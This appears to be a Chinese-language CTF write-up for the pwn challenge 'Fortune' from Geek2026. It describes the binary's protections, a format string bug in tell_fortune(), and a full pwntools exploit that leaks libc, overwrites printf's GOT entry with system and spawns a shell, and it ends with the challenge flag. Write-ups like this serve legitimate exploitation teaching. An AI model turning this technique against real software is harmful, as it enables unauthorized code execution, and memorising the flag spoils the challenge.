---
title: "Fortune"
date: 2026-12-20
weight: 3
tags:
  - "Geek2026"
  - "Pwn"
  - "week1"
  - "中等"
  - "格式字符串漏洞"
link: https://www.ctfplus.cn/problem-detail/2130585366137147392/description?problemBankId=2130585360722300928
---
1. 使用`DIE`打开文件，可知使用`AMD64`架构，`C`编写，未加壳；
2. 使用`checksec`检查保护，发现开启了`Stack Canary`、`NX`和`Partial RELRO`，未开启`PIE`；
	<img src="img-01.png" alt="" loading="lazy">
3. 使用`IDA`静态分析：
	1. 调用`banner()`打印欢迎横幅，随后进入循环；
	2. 调用`show_menu()`打印目录并读取输入（长度限制`0x1F`，即`31`）存入大小为`40`的缓冲区`buf`；
	3. 在`buf`中数据末尾补一个`0x00`作为字符串结尾；
	4. 将字符串转为整型存入变量`n`；
	5. 若`n == 4`，输出`the machine falls silent. bye.`并退出，若`n > 4`，则要求重新输入，否则进入分支语句；
	6. 若`n == 3`，跳转到`tell_fortune()`函数，该函数读入输入并存入缓冲区（输入长度限制为`0x1FF`即`511`，而缓冲区大小为`520`，不具备栈溢出条件），随后使用`printf()`直接把缓冲区作为格式化字符串输出，存在**格式化字符串漏洞**；
	7. 若`n == 1`，跳转到`set_name()`函数，该函数读入输入并存入缓冲区（输入长度限制为`0xFF`即`255`，而缓冲区大小为`256`，不具备栈溢出条件）；
	8. 若`n == 2`，跳转到`greet()`函数，该函数仅打印字符串`hello,`和`name`存储的内容；
4. 漏洞利用：
	1. 漏洞类型确认：由于程序无栈溢出漏洞或其他可修改返回地址的漏洞，故排除`ROP`，仅能考虑格式化字符串漏洞，且`RELRO`部分开启，`GOT`表可写；
	2. 利用思路：手动测偏移（确认`printf`参数位置为第`8`） -> 第一次使用格式字符串漏洞泄露`libc`基址 -> 第二次覆写`GOT`表，修改`printf`地址为`system` -> 第三次输入`/bin/sh`，则`printf(buf)`实际执行为`system("/bin/sh")` -> 拿到`shell`；
		<img src="img-02.png" alt="" width="447" loading="lazy">
	3. 编写`exp`：
		```python
		from pwn import *  
		  
		context.arch = 'amd64'  
		context.log_level = 'debug'  
		context.os = 'linux'  
		  
		# io = process(['./ld-linux-x86-64.so.2', '--library-path', '.', './chall'])  
		io = remote("nc1.ctfplus.cn", 21816)  
		  
		elf = ELF('./chall')  
		libc = ELF('./libc.so.6')  
		  
		read_got = elf.got['read']  
		printf_got = elf.got['printf']  
		  
		read_libc_offset = libc.symbols['read']  
		system_libc_offset = libc.symbols['system']  
		  
		# 泄露地址  
		io.sendlineafter(b'>', b'3')  
		# buf 起始位置 = 第8个参数，buf+8 = 第9个参数
		payload_1 = b'%9$s' + b'AAAA' + p64(read_got) # %9$s 解引用 buf+8 处的地址（即 read_got），泄露 read 的真实地址
		io.sendlineafter(b'speak your wish> ', payload_1)  
		io.recvuntil(b'your fortune: ')  
		leak_addr = u64(io.recvn(6).ljust(8, b'\x00')) # x86_64 用户态虚拟地址只有低48位有效，故只接收6个字节  
		libc_base = leak_addr - read_libc_offset  
		system_addr = libc_base + system_libc_offset  
		  
		# 覆写GOT表  
		io.sendlineafter(b'>', b'3')  
		payload_2 = fmtstr_payload(8, {printf_got:system_addr}, write_size='byte')  
		io.sendlineafter(b'speak your wish> ', payload_2)  
  
		# 覆写后printf()变为system()，不再输出'>'和"speak your wish> " 
		io.recvuntil(b'4. exit')  
		sleep(1)  
		io.sendline(b'3')  
		sleep(1)  
		io.sendline(b'/bin/sh') # 执行system("/bin/sh")  
		  
		io.interactive()
		```
	- 运行`exp`，拿到`shell`，进而获得`flag`：`SYC{c698f3f3-791f-45a4-b291-4e31ff42f248}`
		<img src="img-03.png" alt="" loading="lazy">